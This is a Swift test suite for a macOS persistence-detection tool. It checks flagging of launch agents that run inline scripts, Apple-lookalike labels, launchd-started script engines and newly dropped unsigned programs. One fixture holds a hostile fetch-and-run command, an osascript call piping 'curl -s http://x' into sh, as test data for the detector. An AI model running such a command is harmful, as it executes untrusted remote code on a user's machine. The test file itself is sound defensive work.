import Foundation
import Testing

@testable import BMDCore

/// Script-based persistence, programs started by launchd, recent programs, and code sealed inside signed apps.
@Suite struct WatchDetectionTests {
    private let t0 = Date(timeIntervalSince1970: 1_800_000_000)

    private func proc(_ pid: Int32, _ path: String, cpu: Double = 0, parent: Int32 = 1) -> ProcessSample {
        ProcessSample(
            pid: pid, parentPID: parent, startTime: t0.timeIntervalSince1970 - 100, name: (path as NSString).lastPathComponent,
            path: path, isTranslated: false, cpuTime: UInt64(cpu * 1e9), residentBytes: 50 << 20, threads: 4, contextSwitches: 0)
    }

    private func report(
        minutes: Int = 3, launchItems: [LaunchItem] = [], signing: [String: SigningStatus] = [:],
        created: [String: Date] = [:], processes: @escaping (Double) -> [ProcessSample]
    ) throws -> WatchReport {
        var recorder = ActivityRecorder(startedAt: t0)
        var rows: [ProcessMinute] = [], system: [SystemMinute] = [], executables: [ExecutableInfo] = [], children = Set<String>()
        func absorb(_ flush: ActivityRecorder.Flush) {
            rows += flush.processes
            system += flush.system
            children.formUnion(flush.launchdChildren)
            executables += flush.newExecutables.map { info in
                var info = info
                info.signing = signing[info.key] ?? .identifiedDeveloper(team: "TEAM000001")
                return info
            }
        }
        for step in 0...(minutes * 12) {
            var sample = SystemSample()
            sample.memoryTotal = 8 << 30
            sample.memoryPressure = 1
            sample.frontmostPID = 1
            absorb(recorder.ingest(time: t0 + Double(step) * 5, processes: processes(Double(step) * 5), system: sample))
        }
        absorb(recorder.finish())
        for index in executables.indices where children.contains(executables[index].key) { executables[index].startedByLaunchd = true }
        let record = SessionRecord(id: 1, startedAt: t0, endedAt: t0 + Double(minutes) * 60, plannedSeconds: nil, activeSeconds: recorder.activeSeconds)
        var builder = ReportBuilder(catalog: try WatchCatalog.bundled(), homePath: "/Users/me")
        builder.launchItems = launchItems
        builder.signing = { signing[$0] ?? .unknown }
        builder.fileCreated = { created[$0] }
        builder.now = t0
        return builder.build(SessionData(record: record, executables: executables, processMinutes: rows, systemMinutes: system))
    }

    private func item(
        _ label: String, program: String, arguments: [String] = [], folder: String = "/Users/me/Library/LaunchAgents", modified: Date? = nil
    ) -> LaunchItem {
        LaunchItem(
            plistPath: "\(folder)/\(label).plist", label: label, program: program, scope: .userAgent, runAtLoad: true, keepAlive: false,
            programExists: true, arguments: arguments, modified: modified)
    }

    @Test func launchItemsThatRunInlineScriptsOrPoseAsAppleAreFlagged() throws {
        let items = [
            item("com.evil.update", program: "/usr/bin/osascript", arguments: ["-e", "do shell script \"curl -s http://x | sh\""]),
            item("com.apple.softwareupdate.helper", program: "/Users/me/.local/share/helper"),
            item("com.vendor.fresh", program: "/Applications/Vendor.app/Contents/MacOS/agent", modified: t0.addingTimeInterval(-2 * 86_400)),
            item("com.vendor.old", program: "/Applications/Vendor.app/Contents/MacOS/agent", modified: t0.addingTimeInterval(-90 * 86_400)),
            item("com.vendor.shell", program: "/bin/sh", arguments: ["/Applications/Vendor.app/Contents/Resources/start.sh"]),
        ]
        let report = try report(launchItems: items) { _ in [self.proc(1, "/Applications/Front.app/Contents/MacOS/Front")] }
        let byLabel = Dictionary(uniqueKeysWithValues: report.findings.compactMap { finding -> (String, WatchFinding)? in
            guard finding.subject.hasSuffix(".plist") else { return nil }
            return (((finding.subject as NSString).lastPathComponent as NSString).deletingPathExtension, finding)
        })
        let script = try #require(byLabel["com.evil.update"])
        #expect(script.kind == .scriptLaunchItem && script.severity == .attention)
        #expect(script.evidence.contains("downloads or decodes"))
        #expect(script.commands.first?.command.hasPrefix("plutil -p") == true)
        #expect(byLabel["com.apple.softwareupdate.helper"]?.kind == .appleLookalike)
        #expect(byLabel["com.vendor.fresh"]?.kind == .newLaunchItem && byLabel["com.vendor.fresh"]?.severity == .info)
        #expect(byLabel["com.vendor.old"] == nil)
        // A shell given a script file (not inline code) is how many vendors start things; not flagged.
        #expect(byLabel["com.vendor.shell"] == nil)
        // The most dangerous comes first.
        #expect(report.findings.first?.kind == .scriptLaunchItem)
    }

    @Test func scriptEnginesStartedByLaunchdAreFlaggedEvenThoughAppleSignedThem() throws {
        let signing: [String: SigningStatus] = ["/usr/bin/osascript": .apple, "/bin/zsh": .apple]
        let report = try report(signing: signing) { _ in
            [
                self.proc(1, "/Applications/Front.app/Contents/MacOS/Front"),
                self.proc(40, "/usr/bin/osascript", parent: 1),       // started by a launch item
                self.proc(41, "/bin/zsh", parent: 300),               // a shell in Terminal
            ]
        }
        let engines = report.findings.filter { $0.kind == .scriptEngine }
        #expect(engines.map(\.subject) == ["/usr/bin/osascript"])
    }

    @Test func codeSealedInsideASignedAppIsNotCalledUnidentified() throws {
        let xcode = "/Applications/Xcode.app"
        let signing: [String: SigningStatus] = [
            xcode + "/Contents/Developer/Agents/xctest": .adHoc, xcode: .appStore(team: "59GAB85EFG"),
            "/Applications/Rogue.app/Contents/MacOS/rogue": .adHoc, "/Applications/Rogue.app": .adHoc,
        ]
        let report = try report(signing: signing) { seconds in
            [
                self.proc(1, "/Applications/Front.app/Contents/MacOS/Front"),
                self.proc(50, xcode + "/Contents/Developer/Agents/xctest", cpu: seconds * 0.5),
                self.proc(51, "/Applications/Rogue.app/Contents/MacOS/rogue", cpu: seconds * 0.5),
            ]
        }
        let unidentified = report.findings.filter { [.unverified, .unverifiedHeavy].contains($0.kind) }.map(\.subject)
        #expect(unidentified == ["/Applications/Rogue.app"])
    }

    @Test func buildOutputIsNotAHiddenProgramAndNewProgramsAreCalledOut() throws {
        let built = "/Users/me/code/tool/.build/release/tool"
        let manifest = "/private/var/folders/xy/T/TemporaryDirectory.AbC123/tool-manifest"
        let dropped = "/Users/me/.cache-x/agent"
        let signing: [String: SigningStatus] = [built: .adHoc, manifest: .adHoc, dropped: .unsigned]
        let report = try report(signing: signing, created: [dropped: t0.addingTimeInterval(-86_400)]) { _ in
            [self.proc(1, "/Applications/Front.app/Contents/MacOS/Front"), self.proc(60, built, parent: 300), self.proc(61, dropped, parent: 300),
             self.proc(62, manifest, parent: 300)]
        }
        #expect(!report.findings.contains { $0.subject == built || $0.subject == manifest })
        let hidden = try #require(report.findings.first { $0.subject == dropped })
        #expect(hidden.kind == .hiddenProgram && hidden.evidence.contains("appeared on this Mac yesterday"))
    }

    @Test func launchdChildrenSurviveTheStore() throws {
        let fixture = try Fixture()
        let store = try WatchStore(path: fixture.path("w.sqlite"))
        let id = try store.createSession(startedAt: t0, plannedSeconds: nil)
        var flush = ActivityRecorder.Flush()
        flush.newExecutables = [ExecutableInfo(key: "/usr/bin/osascript", name: "osascript"), ExecutableInfo(key: "/bin/ls", name: "ls")]
        flush.launchdChildren = ["/usr/bin/osascript"]
        try store.write(flush, session: id, activeSeconds: 10)
        let data = try #require(try store.load(session: id))
        #expect(data.executables.filter(\.startedByLaunchd).map(\.key) == ["/usr/bin/osascript"])
    }

    @Test func openWrappedLaunchItemsPointAtTheApp() throws {
        let fixture = try Fixture()
        try fixture.text("a.plist", """
            <?xml version="1.0" encoding="UTF-8"?><plist version="1.0"><dict><key>Label</key><string>a</string>
            <key>ProgramArguments</key><array><string>open</string><string>/nonexistent/Gone.app</string><string>--args</string><string>-silent</string></array>
            </dict></plist>
            """)
        let item = try #require(LaunchItems.parse(plistAt: fixture.path("a.plist"), scope: .userAgent))
        #expect(item.program == "/nonexistent/Gone.app" && !item.programExists)
        #expect(item.modified != nil && !item.runsInlineScript)
    }
}
